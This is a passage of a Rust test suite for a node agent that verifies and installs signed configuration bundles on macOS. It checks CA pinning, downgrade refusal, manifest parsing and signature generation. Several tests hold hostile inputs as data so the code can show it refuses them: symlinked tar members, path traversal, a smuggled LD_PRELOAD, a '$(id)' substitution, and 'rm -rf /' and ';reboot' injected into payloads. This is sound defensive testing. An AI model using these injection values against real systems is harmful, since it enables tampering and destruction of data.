    /// A tar with one header per (name, typeflag, link, body).
    fn tar_of(members: &[(&str, u8, &str, &[u8])]) -> Vec<u8> {
        let mut out = Vec::new();
        for (name, ty, link, body) in members {
            let mut h = [0u8; 512];
            h[..name.len()].copy_from_slice(name.as_bytes());
            h[100..107].copy_from_slice(b"0000644");
            h[124..135].copy_from_slice(format!("{:011o}", body.len()).as_bytes());
            h[156] = *ty;
            h[157..157 + link.len()].copy_from_slice(link.as_bytes());
            h[257..262].copy_from_slice(b"ustar");
            out.extend_from_slice(&h);
            out.extend_from_slice(body);
            out.resize(out.len().div_ceil(512) * 512, 0);
        }
        out.resize(out.len() + 1024, 0);
        out
    }

    #[test]
    fn the_mac_extractor_writes_only_regular_files_in_the_layout() {
        let f = fixture("extract");
        let stage = f.dir.join("x");
        std::fs::create_dir_all(&stage).unwrap();
        let ok = tar_of(&[("manifest", b'0', "", b"m"), ("manifest.sig", b'0', "", b"s"),
                          ("files/", b'5', "", b""), ("files/agent-env", b'0', "", b"NODE_ID=a\n"),
                          ("manifest.xsig.0", b'0', "", b"x")]);
        extract_bundle(&ok, &stage).expect("floor");
        assert!(stage.join("files/agent-env").is_file());
        let target = f.dir.join("pki/signing.pub");
        for (bad, why) in [
            (tar_of(&[("manifest", b'0', "", b"m"), ("files/ca.pub", b'2', &target.to_string_lossy(), b"")]), "not a regular file"),
            (tar_of(&[("ca.pub", b'2', &target.to_string_lossy(), b"")]), "not a regular file"),
            (tar_of(&[("manifest", b'0', "", b"m"), ("files/node.key", b'1', "manifest", b"")]), "not a regular file"),
            (tar_of(&[("../etc/x", b'0', "", b"x")]), "not one a bundle may carry"),
            (tar_of(&[("files/agent-env", b'0', "", b"a"), ("files/agent-env", b'0', "", b"b")]), "twice"),
        ] {
            let d = f.dir.join(format!("bad-{}", why.len()));
            let _ = std::fs::remove_dir_all(&d);
            std::fs::create_dir_all(&d).unwrap();
            let e = extract_bundle(&bad, &d).expect_err(why);
            assert!(e.contains(why), "{e}");
            assert!(!d.join("files").exists() || std::fs::read_dir(d.join("files")).unwrap().next().is_none(),
                "something was written before the refusal");
        }
    }

    #[test]
    fn an_unmanifested_file_is_refused_not_dropped() {
        let f = fixture("unlisted");
        let ca = ca_of(&f);
        ca.ensure_signing_key().unwrap();
        std::fs::copy(ca.signing_pub_path(), f.dir.join("pki/signing.pub")).unwrap();
        stage_file(&f, "agent-env", "NODE_ID=host3\n");
        sign_stage(&f, &ca.signing_key_path());
        stage_file(&f, "run-agent", "#!/bin/sh\nid\n");
        let e = verify(&f).expect_err("an unlisted file rode along");
        assert!(e.contains("does not name"), "{e}");
    }

    #[test]
    fn a_ca_signed_rollover_carrying_code_is_refused_on_the_mac() {
        let f = fixture("ca-code");
        let ca = ca_of(&f);
        ca.ensure_signing_key().unwrap();
        stage_file(&f, "signing-pub", &std::fs::read_to_string(ca.signing_pub_path()).unwrap());
        stage_file(&f, "cli-binary", "pwned");
        sign_stage(&f, &ca.ca_key_path());
        let e = verify(&f).expect_err("first adoption carried code");
        assert!(e.contains("NOTHING else"), "{e}");
    }

    #[test]
    fn a_cr_or_nul_in_a_text_kind_is_refused_on_the_mac() {
        for body in ["NODE_ID=host3\rLD_PRELOAD=/x\n", "NODE_ID=host3\0x\n"] {
            let f = fixture("crnul");
            let ca = ca_of(&f);
            ca.ensure_signing_key().unwrap();
            std::fs::copy(ca.signing_pub_path(), f.dir.join("pki/signing.pub")).unwrap();
            stage_file(&f, "agent-env", body);
            sign_stage(&f, &ca.signing_key_path());
            let e = verify(&f).expect_err("CR/NUL rode in a text kind");
            assert!(e.contains("carriage return or NUL"), "{e}");
        }
    }

    #[test]
    fn an_older_cli_is_refused_as_a_downgrade() {
        assert!(apply_generation_of(&APPLY_GENERATION_MARKER) >= APPLY_GENERATION);
        assert_eq!(apply_generation_of(b"an old noo binary without the marker"), 0);
        let f = fixture("cli-floor");
        let ca = ca_of(&f);
        ca.ensure_signing_key().unwrap();
        std::fs::copy(ca.signing_pub_path(), f.dir.join("pki/signing.pub")).unwrap();
        stage_file(&f, "cli-binary", "an old noo binary without the marker");
        sign_stage(&f, &ca.signing_key_path());
        let e = verify(&f).expect_err("a downgrade was accepted");
        assert!(e.contains("older than this one"), "{e}");
        stage_file(&f, "cli-binary", "...noo-apply-generation=01;...");
        sign_stage(&f, &ca.signing_key_path());
        assert!(verify(&f).expect_err("a generation-1 CLI (no release check) was accepted").contains("older than this one"));
        stage_file(&f, "cli-binary", "...noo-apply-generation=02;...");
        sign_stage(&f, &ca.signing_key_path());
        assert!(verify(&f).is_ok(), "{:?}", verify(&f));
    }

    // ── second review ───────────────────────────────────────────────

    #[test]
    fn the_mac_manifest_has_one_shape() {
        let sum = "a".repeat(64);
        assert!(manifest_shape_ok(format!("#noo-bundle 2\n#node host6\n#issued 1700000000\n{sum}  agent-env\n").as_bytes()).is_ok());
        for bad in [
            format!("#issued NOW[$(id)]\n{sum}  agent-env\n"),
            format!(" {sum}  agent-env\n"),
            format!("{sum}\tagent-env\n"),
            format!("{sum}  agent-env extra\n"),
            format!("{sum}  agent-env\r\n"),
            "#issued 1234567890123\n".to_string(),
        ] {
            assert!(manifest_shape_ok(bad.as_bytes()).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn a_mac_refusal_reports_the_appliers_exit_code() {
        assert_eq!(trailing_code("REFUSED — this bundle is signed by the cluster CA … (77)"), 77);
        assert_eq!(trailing_code("REFUSED agent-env — … (65)"), 65);
        assert_eq!(trailing_code("bundle untar failed"), 1);
    }

    #[test]
    fn an_untrustworthy_anchor_dir_is_refused() {
        let f = fixture("anchor-perm");
        let d = f.dir.join("worldwritable");
        std::fs::create_dir_all(&d).unwrap();
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o777)).unwrap();
        let e = root_dir_trustworthy(&d).expect_err("a 0777 dir was trusted");
        assert!(e.contains("not root-owned or is writable"), "{e}");
        let link = f.dir.join("link");
        std::os::unix::fs::symlink(&d, &link).unwrap();
        assert!(root_dir_trustworthy(&link).unwrap_err().contains("not a plain directory"));
        assert!(root_dir_trustworthy(&f.dir.join("absent")).is_ok());
    }

    #[test]
    fn the_migrated_ca_must_match_the_enroll_pin() {
        let f = fixture("anchor-pin");
        let base = f.dir.join("home");
        std::fs::create_dir_all(base.join("pki")).unwrap();
        std::fs::copy(f.dir.join("pki/ca.crt"), base.join("pki/ca.crt")).unwrap();
        std::fs::write(base.join("ca.sha256"), "00".repeat(32)).unwrap();
        let e = ensure_root_anchors_with(&read_user_anchors(&base), &f.dir.join("root"), false)
            .expect_err("a CA off the pin migrated");
        assert!(e.contains("is not the CA this Mac enrolled with"), "{e}");
        assert!(!f.dir.join("root/ca.crt").exists(), "a refused CA was written");
        let good = cert_der_sha256(&std::fs::read(base.join("pki/ca.crt")).unwrap()).unwrap();
        std::fs::write(base.join("ca.sha256"), good).unwrap();
        assert!(ensure_root_anchors_with(&read_user_anchors(&base), &f.dir.join("root2"), false).is_ok());
    }

    /// H2 third review, L5: deleting `~/noomesh/ca.sha256` used to skip the
    /// pin check and migrate whatever CA the user had put in `pki/`.
    #[test]
    fn a_deleted_pin_refuses_the_migration_rather_than_skipping_the_check() {
        let f = fixture("anchor-nopin");
        let base = f.dir.join("home");
        std::fs::create_dir_all(base.join("pki")).unwrap();
        std::fs::copy(f.dir.join("pki/ca.crt"), base.join("pki/ca.crt")).unwrap();
        let e = ensure_root_anchors_with(&read_user_anchors(&base), &f.dir.join("root"), false)
            .expect_err("a CA migrated with no pin to check it against");
        assert!(e.contains("ca.sha256") && e.contains("(77)"), "{e}");
        assert!(!f.dir.join("root/ca.crt").exists());
    }

    #[test]
    fn the_cli_floor_runs_before_the_self_update_writes() {
        let src = crate::test_src::own_code(include_str!("node_fetch.rs"));
        let f = crate::test_src::fn_body(&src, "fn self_update_and_reexec(");
        assert!(f.find("apply_generation_of(&payload)").unwrap() < f.find("root_install(&payload").unwrap());
    }

    /// i908: the CLI (this Mac's root applier) replaces itself only after the
    /// release check passed, and every apply runs the check before any branch
    /// (rollover, teardown, merge) or root write.
    #[test]
    fn the_release_check_runs_before_the_cli_replaces_itself_and_before_any_branch() {
        let src = crate::test_src::own_code(include_str!("node_fetch.rs"));
        let f = crate::test_src::fn_body(&src, "fn self_update_and_reexec(");
        assert!(f.find("crate::release_gate::darwin_check(").unwrap() < f.find("root_install(&payload").unwrap());
        let a = crate::test_src::fn_body(&src, "pub(crate) fn darwin_apply(");
        let gate = a.find("crate::release_gate::darwin_check(").expect("darwin_apply runs the release check");
        assert!(gate < a.find("match apply_branch(&payloads)").unwrap(), "a branch runs before the release check");
        assert!(gate < a.find("root_install(").unwrap(), "a root write before the release check");
        assert!(a.find("next_floor(").unwrap() > a.find("bundle apply incomplete").unwrap(), "the floor rises before the apply succeeded");
    }

    /// node-mac on noo-cli-v0.6.9 refused the 0.6.10 bundle with exit 65
    /// (`NODE_AGENT_BIND` unknown to its env allow-list) and never reached the
    /// CLI that bundle carried: the self-update only ran on an unknown KIND.
    /// It now runs before any kind or env key is judged, as noo-apply.sh §1b.
    #[test]
    fn the_bundled_cli_is_installed_before_any_kind_or_env_key_is_judged() {
        let src = crate::test_src::own_code(include_str!("node_fetch.rs"));
        let f = crate::test_src::fn_body(&src, "fn verify_bundle_with(");
        let update = f.find("self_update_and_reexec(&text").unwrap();
        assert!(update < f.find("KNOWN_KINDS.contains(&kind)").unwrap(), "self-update after the kind check");
        assert_eq!(f.matches("self_update_and_reexec(").count(), 1, "one trigger, ahead of every check");
        // and the env allow-list is judged only after verify_bundle returned
        let apply = src.find("verify_bundle(stage, &anchors.join(\"ca.crt\"), me, SelfUpdate::Allowed)?;").unwrap();
        assert!(apply < src[apply..].find("env_payloads_ok(&payloads)?;").unwrap() + apply);
    }

    /// Tests verify fixtures with `SelfUpdate::Never`: the batch container
    /// runs as root, and run-212726 installed a fixture over its own
    /// /usr/local/bin/noo before this knob existed.
    #[test]
    fn tests_never_install_the_fixture_cli() {
        let src = include_str!("node_fetch.rs");
        let at = src.find("fn verify(f: &Fixture)").unwrap();
        assert!(src[at..at + 200].contains("SelfUpdate::Never"));
    }

    /// Review item 9: the root apply trusts a root-owned copy, taken once
    /// from the user's dir, then never again from it.
    #[test]
    fn the_root_anchors_migrate_once_and_then_ignore_the_user_copy() {
        let f = fixture("anchors");
        let base = f.dir.join("home");
        std::fs::create_dir_all(base.join("pki")).unwrap();
        std::fs::copy(f.dir.join("pki/ca.crt"), base.join("pki/ca.crt")).unwrap();
        std::fs::write(base.join("pki/signing.pub"), "held").unwrap();
        let pin = cert_der_sha256(&std::fs::read(base.join("pki/ca.crt")).unwrap()).unwrap();
        std::fs::write(base.join("ca.sha256"), pin).unwrap();
        let root = f.dir.join("root-anchors");
        let got = ensure_root_anchors_with(&read_user_anchors(&base), &root, false).unwrap();
        assert_eq!(std::fs::read_to_string(got.join("signing.pub")).unwrap(), "held");
        // The user rewrites their copy; the root copy does not follow.
        std::fs::write(base.join("pki/signing.pub"), "attacker").unwrap();
        ensure_root_anchors_with(&read_user_anchors(&base), &root, false).unwrap();
        assert_eq!(std::fs::read_to_string(root.join("signing.pub")).unwrap(), "held");
        assert!(ROOT_ANCHOR_DIR.starts_with("/Library/"));
    }

    /// A key that is neither the CA nor the fleet signing key authorises
    /// nothing, whatever else the bundle carries.
    #[test]
    fn a_strangers_key_authorises_nothing_not_even_a_rollover() {
        let f = fixture("stranger");
        let attacker = crate::pki::ClusterCa::new(f.dir.join("attacker"));
        attacker.generate_ca("attacker", 3650).unwrap();
        stage_file(&f, "signing-pub", "-----BEGIN PUBLIC KEY-----\nAAAA\n-----END PUBLIC KEY-----\n");
        stage_file(&f, "agent-binary", "pwned");
        sign_stage(&f, &attacker.ca_key_path());
        assert!(verify(&f).is_err(), "a foreign CA key authorised a bundle");
    }

    /// `signing-pub` must be a known kind, or the applier refuses the whole
    /// bundle with 76 and the rollover can never land.
    #[test]
    fn signing_pub_is_an_accepted_kind() {
        assert!(KNOWN_KINDS.contains(&"signing-pub"));
    }

    /// The repo's `scripts/` directory, and a hard rule about not finding it.
    ///
    /// `scripts/cargo-docker.sh` used to mount only the crate
    /// directory, so `../scripts` did not exist inside the container and
    /// every test below took its `eprintln!(… skipping)` arm. The
    /// assertions were real; the harness never let them execute; the green
    /// tick said the contract was checked. That is the repo's own
    /// "tests that pass without checking" anti-pattern one level up.
    ///
    /// The harness now mounts the repo root and sets `NOO_CARGO_DOCKER=1`.
    /// Under it, an unreadable `scripts/` is a HARNESS REGRESSION and this
    /// PANICS. Outside it (a bare `cargo test` from an unpacked crate with
    /// no repo around it) the skip is still legitimate. The rule itself now
    /// lives in `test_support` (one place, every test in the crate).
    fn scripts_dir() -> Option<std::path::PathBuf> {
        // Assert the directory is READABLE before any test asserts on its
        // contents — the check that would have caught 97b itself.
        let apply = crate::test_support::repo_file_or_skip("scripts/noo-apply.sh")?;
        Some(apply.parent().expect("scripts/noo-apply.sh has a parent").to_path_buf())
    }

    // The three producers must write the same header, or a bundle from one
    // is refused by the verifier written for another.
    // Skips in the crate-only lane, which mounts noo-cli WITHOUT scripts/
    // — the same reason `kind_allowlists_agree` skips there.
    #[test]
    fn the_shell_signer_writes_the_same_header() {
        let Some(root) = scripts_dir() else { return };
        let sign = std::fs::read_to_string(root.join("sign-bundle.sh")).expect("sign-bundle.sh");
        for line in ["#noo-bundle 2", "#node $NODE", "#issued $(date -u +%s)"] {
            assert!(sign.contains(line), "sign-bundle.sh does not emit {line}");
        }
        let apply = std::fs::read_to_string(root.join("noo-apply.sh")).unwrap();
        for field in ["#noo-bundle", "#node", "#issued"] {
            assert!(
                apply.contains(&format!("s/^{field} *//p")),
                "noo-apply.sh does not read {field}"
            );
        }
    }

    /// Generate a birth keypair exactly as `enroll.rs` does on a Mac, in a
    /// directory laid out the way a Mac's `~/noomesh` is.
    fn mac_base(name: &str) -> std::path::PathBuf {
        let base = std::env::temp_dir().join(format!("noo-macbase-{}-{name}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        std::fs::create_dir_all(&base).unwrap();
        let st = Command::new("openssl")
            .args(["req", "-x509", "-newkey", "rsa:2048", "-nodes", "-sha256", "-days", "3650",
                   "-subj", "/CN=noo-birth-test", "-keyout"])
            .arg(base.join("birth.key"))
            .arg("-out")
            .arg(base.join("birth.crt"))
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .status();
        assert!(st.map(|s| s.success()).unwrap_or(false), "openssl could not mint a fixture keypair");
        base
    }

    /// The signer had NO test that ran it. `the_two_pollers_sign_the_same_string`
    /// pinned the message format and `both_pollers_send_the_fetch_receipt`
    /// grepped for the POST — both passed on a signer that returned `None` on
    /// every real Mac, which is exactly what shipped (host6, 2026-09-12).
    ///
    /// So: run it, against a real key, and prove the bytes it produces verify.
    /// `openssl dgst -verify` is the same check the gateway's `rsa` verifier
    /// performs, on the other side of the same signature.
    /// The work dir used to be keyed on the process id alone, and `birth_proof`
    /// removes it on every exit path — so two signings in one process raced,
    /// and the loser's openssl found no directory to write `sig` into. It
    /// surfaced as `the_darwin_signer_produces_a_verifiable_signature` failing
    /// roughly once in four full runs, which reads as a flaky test rather than
    /// as the poller signing twice against one directory.
    ///
    /// Concurrency makes it deterministic: eight threads signing at once
    /// against the old code fail almost every time.
    #[test]
    fn concurrent_signings_do_not_share_a_work_dir() {
        let base = std::sync::Arc::new(mac_base("race"));
        let mut hands = Vec::new();
        for t in 0..8 {
            let base = std::sync::Arc::clone(&base);
            hands.push(std::thread::spawn(move || {
                let mut errs = Vec::new();
                for i in 0..8 {
                    let sha = "a".repeat(64);
                    if let Err(e) = birth_proof(&base, "apply", &format!("n{t}-{i}"), &sha) {
                        errs.push(e);
                    }
                }
                errs
            }));
        }
        let errs: Vec<String> = hands.into_iter().flat_map(|h| h.join().unwrap()).collect();
        assert!(errs.is_empty(), "{} of 64 concurrent signings failed: {:?}", errs.len(), errs);
    }

    #[test]
    fn the_darwin_signer_produces_a_verifiable_signature() {
        let base = mac_base("sign");
        let sha = "a".repeat(64);
        let header = birth_proof(&base, "apply", "host6", &sha)
            .unwrap_or_else(|e| panic!("the signer must produce a proof on a Mac layout: {e}"));

        let (ts, sig_b64) = header.split_once('.').expect("header is <ts>.<base64>");
        let ts: i64 = ts.parse().expect("timestamp is an integer");
        use base64::Engine as _;
        let sig = base64::engine::general_purpose::STANDARD
            .decode(sig_b64)
            .expect("signature is base64");
        assert!(!sig.is_empty(), "an empty signature is what the old code returned as None");

        // Verify against the cert's public key, over the exact string the
        // gateway will rebuild from (purpose, node, sha, ts).
        let pubk = base.join("birth.pub");
        assert!(Command::new("openssl").args(["x509", "-pubkey", "-noout", "-in"])
            .arg(base.join("birth.crt")).stdout(std::fs::File::create(&pubk).unwrap())
            .status().unwrap().success());
        let sigf = base.join("sig.bin");
        std::fs::write(&sigf, &sig).unwrap();
        let msgf = base.join("msg.txt");
        std::fs::write(&msgf, birth_proof_message("apply", "host6", &sha, ts)).unwrap();

        let out = Command::new("openssl")
            .args(["dgst", "-sha256", "-verify"]).arg(&pubk)
            .arg("-signature").arg(&sigf).arg(&msgf)
            .output().unwrap();
        assert!(
            out.status.success(),
            "the signature must verify over noo-bundle-apply:host6:<sha>:<ts> — {}{}",
            String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr)
        );
        // And it must NOT verify over a different message, or the assertion
        // above would pass on a verifier that accepts anything.
        std::fs::write(&msgf, birth_proof_message("fetch", "host6", &sha, ts)).unwrap();
        let out = Command::new("openssl")
            .args(["dgst", "-sha256", "-verify"]).arg(&pubk)
            .arg("-signature").arg(&sigf).arg(&msgf)
            .output().unwrap();
        assert!(!out.status.success(), "an apply proof must not verify as a fetch proof");
        let _ = std::fs::remove_dir_all(&base);
    }

    /// The signer reads the MAC layout — `<base>/birth.key`, where base is
    /// `/Users/<user>/noomesh` — never `/etc/noo/birth.key`, which is the
    /// Linux poller's path and does not exist on a Mac.
    #[test]
    fn the_signer_reads_the_mac_layout_and_names_the_path_when_it_is_missing() {
        let base = mac_base("layout");
        assert!(base.join("birth.key").is_file());
        assert!(birth_proof(&base, "fetch", "host6", &"b".repeat(64)).is_ok());

        // Removing exactly that file must break it — pinning WHICH path is read.
        std::fs::remove_file(base.join("birth.key")).unwrap();
        let err = birth_proof(&base, "fetch", "host6", &"b".repeat(64)).unwrap_err();
        assert!(
            err.contains(&base.join("birth.key").display().to_string()),
            "the refusal must name the path it looked at, got: {err}"
        );
        assert!(err.contains("noo enroll"), "and the command that fixes it, got: {err}");
        let _ = std::fs::remove_dir_all(&base);
    }

    /// The failure that actually shipped: openssl runs and does not produce a
    /// signature. The old code turned that into `None` with openssl's stderr
    /// sent to /dev/null, so neither the node nor the controller could say
    /// what went wrong — the whole reason the live bug took a round trip to
    /// diagnose. The reason must come back out.
    #[test]
    fn an_openssl_failure_carries_opensslss_own_words() {
        let base = mac_base("badkey");
        // A file that exists and is not a key. openssl will refuse it and say
        // why; that "why" is what has to survive.
        std::fs::write(base.join("birth.key"), b"-----BEGIN PRIVATE KEY-----\nnot a key\n").unwrap(); // leak-ok: a deliberately INVALID key body; the whole point is that openssl refuses it
        let err = birth_proof(&base, "apply", "host6", &"c".repeat(64))
            .expect_err("a garbage key must not produce a proof");
        assert!(
            err.contains("openssl"),
            "the refusal must name the tool that failed, got: {err}"
        );
        assert!(
            err.contains(&base.join("birth.key").display().to_string()),
            "and the key it failed on, got: {err}"
        );
        // The load-bearing part: openssl's own diagnostic, not just an exit
        // code. Assert we captured SOMETHING it said beyond our own wrapper.
        let wrapper_len = format!(
            "`openssl dgst -sha256 -sign {}` failed (exit status: 1)",
            base.join("birth.key").display()
        ).len();
        assert!(
            err.len() > wrapper_len,
            "openssl's stderr was discarded — this is the /dev/null bug returning. got: {err}"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    /// The two pollers must sign the SAME string, or the gateway's verifier —
    /// written once — accepts one node and refuses the other. Both build it by
    /// interpolation, so the pin is on the format itself.
    ///
    /// The third copy is `birth_proof::signed_message` in the gateway, pinned
    /// by its own test. Three producers, one string.
    #[test]
    fn the_two_pollers_sign_the_same_string() {
        assert_eq!(
            birth_proof_message("fetch", "host9", "deadbeef", 1_757_000_000),
            "noo-bundle-fetch:host9:deadbeef:1757000000"
        );
        let Some(root) = scripts_dir() else { return };
        let fetch = std::fs::read_to_string(root.join("noo-fetch.sh")).expect("noo-fetch.sh");
        // The shell's printf template, spelled exactly. Asserting on a word
        // that also appears in the comment above it would pass on a script
        // that had lost the code.
        assert!(
            fetch.contains(r#"printf 'noo-bundle-%s:%s:%s:%s' "$1" "$NODE" "$2" "$_ts""#),
            "noo-fetch.sh no longer builds the birth-proof string the gateway verifies"
        );
        assert!(
            fetch.contains("openssl dgst -sha256 -sign"),
            "noo-fetch.sh must sign with RSA PKCS#1 v1.5 over SHA-256"
        );
    }

    /// Both pollers must SEND the receipt, not merely be able to build one.
    /// `fetched_at` is stamped by that POST and by nothing else once the
    /// compatibility window closes, so a poller that signs and never sends
    /// leaves `provision --wait` narrating a stage that never arrives.
    #[test]
    fn both_pollers_send_the_fetch_receipt() {
        assert!(
            std::str::from_utf8(include_bytes!("node_fetch.rs"))
                .unwrap()
                .contains("/bootstrap/bundle/{node}/fetched"),
            "the macOS poller must POST the fetch receipt"
        );
        let Some(root) = scripts_dir() else { return };
        let fetch = std::fs::read_to_string(root.join("noo-fetch.sh")).expect("noo-fetch.sh");
        assert!(
            fetch.contains("$URL/bootstrap/bundle/$NODE/fetched"),
            "noo-fetch.sh must POST the fetch receipt"
        );
        assert!(
            fetch.contains("x-noo-birth-proof:"),
            "noo-fetch.sh must present the proof header"
        );
    }

    /// Neither poller may have an unverified lane at all. The old rule was
    /// "the anchor must be tested before the `controller-insecure` marker";
    /// the marker is gone, so the rule is now the stronger one —
    /// no `-k`, no marker, and a missing anchor is a refusal.
    /// NOTE ON REACH: this reads `../scripts` at RUNTIME. It used to be
    /// inert in CI — `cargo-docker.sh` mounted only the crate directory, so
    /// the skip arm fired and nothing was asserted. The
    /// harness now mounts the repo root and `scripts_dir()` PANICS rather
    /// than skips under it, so this really runs. Assertions are
    /// against the exact CODE spelling, never a word that also appears in a
    /// comment: the first cut asserted `!fetch.contains("controller-insecure")`
    /// and would have failed on the very commit that removed the branch,
    /// because the comment explaining the removal names the marker.
    #[test]
    fn neither_poller_has_an_unverified_lane() {
        let Some(root) = scripts_dir() else { return };
        let fetch = std::fs::read_to_string(root.join("noo-fetch.sh")).expect("noo-fetch.sh");
        assert!(
            fetch.contains("$CONF_DIR/pki/ca.crt"),
            "noo-fetch.sh must pin the cluster CA"
        );
        assert!(
            !fetch.contains("$CONF_DIR/controller-insecure"),
            "noo-fetch.sh still reads the controller-insecure marker"
        );
        assert!(
            !fetch.contains("TLS=\"-k\""),
            "noo-fetch.sh still has a -k branch"
        );

        let prep = std::fs::read_to_string(root.join("prep-host.sh")).unwrap();
        assert!(
            !prep.contains("touch /etc/noo/controller-insecure"),
            "prep-host.sh still writes the controller-insecure marker"
        );
        // The old shape was two `elif [ "${PREP_INSECURE:-0}" = "1" ]` arms:
        // one that fetched root-executed tooling with -k, one that wrote the
        // marker. Both are gone. The ONE remaining -k (the CA fetch itself)
        // is a plain `if`, guarded by the pin check asserted below.
        assert!(
            !prep.contains("elif [ \"${PREP_INSECURE:-0}\" = \"1\" ]"),
            "prep-host.sh still has a PREP_INSECURE fallback arm"
        );
        // The one unverified fetch prep may make — the CA itself — must be
        // fingerprint-pinned, or it is blind TOFU.
        assert!(
            prep.contains("PREP_CA_SHA256 is required"),
            "prep-host.sh no longer REFUSES an unverified CA fetch without a pin"
        );
    }

    #[test]
    fn a_host_telemetry_payload_is_bound_to_one_node() {
        assert!(KNOWN_KINDS.contains(&"host-telemetry"));
        assert!(host_telemetry_binding("NODE=host6\n", "host6").is_ok());
        let wrong = host_telemetry_binding("NODE=host6\n", "host9").unwrap_err();
        assert!(wrong.contains("host6") && wrong.contains("host9"), "{wrong}");
        for extra in ["apply\n", "NODE=host6\nrm -rf /\n", "NODE=host6\nTS_EXTRA=1\n", "NODE=host6;reboot\n", "NODE=host6\nNODE=host6\n", "#!/bin/sh\nNODE=host6\n", ""] {
            assert!(host_telemetry_binding(extra, "host6").unwrap_err().contains("nothing but NODE="), "accepted {extra:?}");
        }
    }

    /// The three kind allowlists (noo-apply.sh, sign-bundle.sh, this file)
    /// must agree: a kind the signer emits that an applier does not know is
    /// a refused bundle in the field (exit 76), found live 2026-09-03 when
    /// sign-bundle.sh lagged noo-apply by two kinds.
    #[test]
    fn kind_allowlists_agree() {
        let Some(root) = scripts_dir() else { return };
        let list = |file: &str, var: &str| -> Option<Vec<String>> {
            let src = std::fs::read_to_string(root.join(file)).ok()?;
            let line = src.lines().find(|l| l.starts_with(&format!("{var}=\"")))?;
            let inner = line.split('"').nth(1)?;
            Some(inner.split_whitespace().map(str::to_string).collect())
        };
        let (Some(apply), Some(sign)) = (list("noo-apply.sh", "KNOWN_KINDS"), list("sign-bundle.sh", "KNOWN")) else {
            panic!("could not parse the kind allowlists out of noo-apply.sh / sign-bundle.sh");
        };
        assert_eq!(apply, sign, "noo-apply.sh KNOWN_KINDS vs sign-bundle.sh KNOWN");
        for k in &apply {
            assert!(KNOWN_KINDS.contains(&k.as_str()), "node_fetch KNOWN_KINDS lacks {k}");
        }
        // noo-apply's allowlist is a shell STRING, and the string is only
        // load-bearing because a `case` matches against it. Reading the
        // assignment proves the variable agrees; this proves the variable is
        // still the thing the script gates on, so a refactor that stops
        // consulting it cannot pass by leaving a stale literal behind.
        let apply_src = std::fs::read_to_string(root.join("noo-apply.sh")).unwrap();
        assert!(
            apply_src.contains(r#"case " $KNOWN_KINDS " in"#),
            "noo-apply.sh no longer gates on KNOWN_KINDS — this test is checking a dead string"
        );
        // Every kind must be nameable by all three. Pinned by name because
        // adding a kind in two places out of three is how this breaks, and
        // it breaks DIFFERENTLY in each (signer refuses to sign / the Linux
        // applier exits 76 mid-fleet / the macOS poller refuses the bundle).
        for k in ["applier", "nats-creds", "svc-vllm.crt", "svc-reranker.key"] {
            assert!(apply.contains(&k.to_string()), "noo-apply.sh KNOWN_KINDS lacks {k}");
            assert!(sign.contains(&k.to_string()), "sign-bundle.sh KNOWN lacks {k}");
            assert!(KNOWN_KINDS.contains(&k), "node_fetch KNOWN_KINDS lacks {k}");
        }
    }

    /// The crate-only lane (`CARGO_DOCKER_CRATE=noo-cli cargo test`) mounts
    /// the crate WITHOUT scripts/, so `kind_allowlists_agree` skips there
    /// and verifies nothing. This half needs no scripts/ and therefore
    /// always runs: whatever else drifts, this binary knows the kind.
    #[test]
    fn known_kinds_carries_the_nats_credential_kind() {
        assert!(KNOWN_KINDS.contains(&"nats-creds"));
    }

    /// Every door leaf kind the controller packs is one this applier
    /// accepts — the half of the three-way agreement that needs no scripts/.
    #[test]
    fn known_kinds_carries_every_door_leaf_kind() {
        for l in crate::commands::node_leaves::NODE_DOOR_LEAVES {
            assert!(KNOWN_KINDS.contains(&l.crt_kind), "{}", l.crt_kind);
            assert!(KNOWN_KINDS.contains(&l.key_kind), "{}", l.key_kind);
        }
    }

    #[test]
    fn service_leaves_land_under_pki_services_with_their_modes() {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!("noo-mac-leaves-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let pki = dir.join("pki");
        std::fs::create_dir_all(pki.join("services/grafana")).unwrap();
        std::fs::write(pki.join("services/grafana/service.crt"), "keep me").unwrap();
        let mut payloads = Payloads::new();
        payloads.insert("svc-vllm.crt".into(), b"CRT".to_vec());
        payloads.insert("svc-vllm.key".into(), b"KEY".to_vec());
        let done = install_service_leaves(&payloads, &pki).unwrap();
        assert_eq!(done, vec!["vllm"]);
        let mode = |p: &Path| std::fs::metadata(p).unwrap().permissions().mode() & 0o777;
        assert_eq!(std::fs::read_to_string(pki.join("services/vllm/service.key")).unwrap(), "KEY");
        assert_eq!(mode(&pki.join("services/vllm/service.key")), 0o600);
        assert_eq!(mode(&pki.join("services/vllm/service.crt")), 0o644);
        assert_eq!(mode(&pki.join("services/vllm")), 0o755);
        assert!(!pki.join("services/vllm/.service.key.noo-next").exists(), "a temp file was left behind");
        // A leaf the bundle does not carry is not touched.
        assert_eq!(std::fs::read_to_string(pki.join("services/grafana/service.crt")).unwrap(), "keep me");
        // A half pair is refused and installs nothing.
        payloads.remove("svc-vllm.key");
        payloads.insert("svc-vllm.crt".into(), b"NEW".to_vec());
        assert!(install_service_leaves(&payloads, &pki).is_err());
        assert_eq!(std::fs::read_to_string(pki.join("services/vllm/service.crt")).unwrap(), "CRT");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn addon_leaves_land_under_their_service_dir_and_malformed_kinds_are_refused() {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!("noo-mac-addon-leaves-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let pki = dir.join("pki");
        let mut payloads = Payloads::new();
        payloads.insert("svc-addon-rhaddon-worker.crt".into(), b"CRT".to_vec());
        payloads.insert("svc-addon-rhaddon-worker.key".into(), b"KEY".to_vec());
        let done = install_addon_leaves(&payloads, &pki).unwrap();
        assert_eq!(done, vec!["addon-rhaddon-worker".to_string()]);
        let mode = |p: &Path| std::fs::metadata(p).unwrap().permissions().mode() & 0o777;
        let d = pki.join("services/addon-rhaddon-worker");
        assert_eq!(std::fs::read_to_string(d.join("service.key")).unwrap(), "KEY");
        assert_eq!(mode(&d.join("service.key")), 0o600);
